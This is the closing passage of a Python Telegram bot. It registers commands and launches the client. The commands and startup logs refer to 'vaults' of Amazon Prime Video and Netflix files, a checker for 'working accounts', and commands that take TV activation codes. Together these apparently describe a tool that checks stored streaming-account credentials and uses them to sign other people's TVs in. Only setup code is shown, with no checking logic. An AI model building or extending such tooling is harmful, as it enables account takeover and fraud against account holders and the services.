            BotCommand("start",  "Welcome + menu"),
            BotCommand("menu",   "Buttons"),
            BotCommand("browse", "Vault browser"),
            BotCommand("amzn",   "/amzn TV <6char> — PrimeVideo"),
            BotCommand("tv",     "/tv <8digit> — Netflix"),
            BotCommand("check",  "Full analysis (privileged)"),
            BotCommand("health", "VPS health (privileged)"),
            BotCommand("files",  "Vault files (privileged)"),
            BotCommand("stats",  "Working accounts"),
        ])
        log.info("bot commands registered")
    except Exception as e:
        log.warning(f"set_bot_commands: {e}")


def main():
    if not BOT_TOKEN:
        print("=" * 56)
        print("[!] BOT_TOKEN not set")
        print("[!] API_ID and API_HASH also required for cbgram")
        print("=" * 56)
        return 0
    if not API_ID or not API_HASH:
        print("[FATAL] API_ID and API_HASH required for cbgram (MTProto)")
        print("  get from https://my.telegram.org → API development tools")
        return 1

    log.info(f"cbgram client starting")
    log.info(f"vaults: amzn={len(_list_kind('amzn'))} nflx={len(_list_kind('nflx'))}")
    log.info(f"workers: {CHECK_WORKERS} (tuned for 3 cores / 6GB RAM)")
    log.info(f"privileged: {sorted(PRIVILEGED_IDS)}")
    log.info(f"transport: {'httpx' if HAS_HTTPX else 'stdlib'}")
    log.info(f"rar: {'rarfile' if HAS_RARFILE else 'binary fallback'}")

    try:
        app.run(_post_init())
    except KeyboardInterrupt:
        log.info("interrupted")
    return 0


if __name__ == "__main__":
    try: sys.exit(main())
    except KeyboardInterrupt: sys.exit(0)
    except Exception as e:
        print(f"[FATAL] {e}", file=sys.stderr); sys.exit(1)
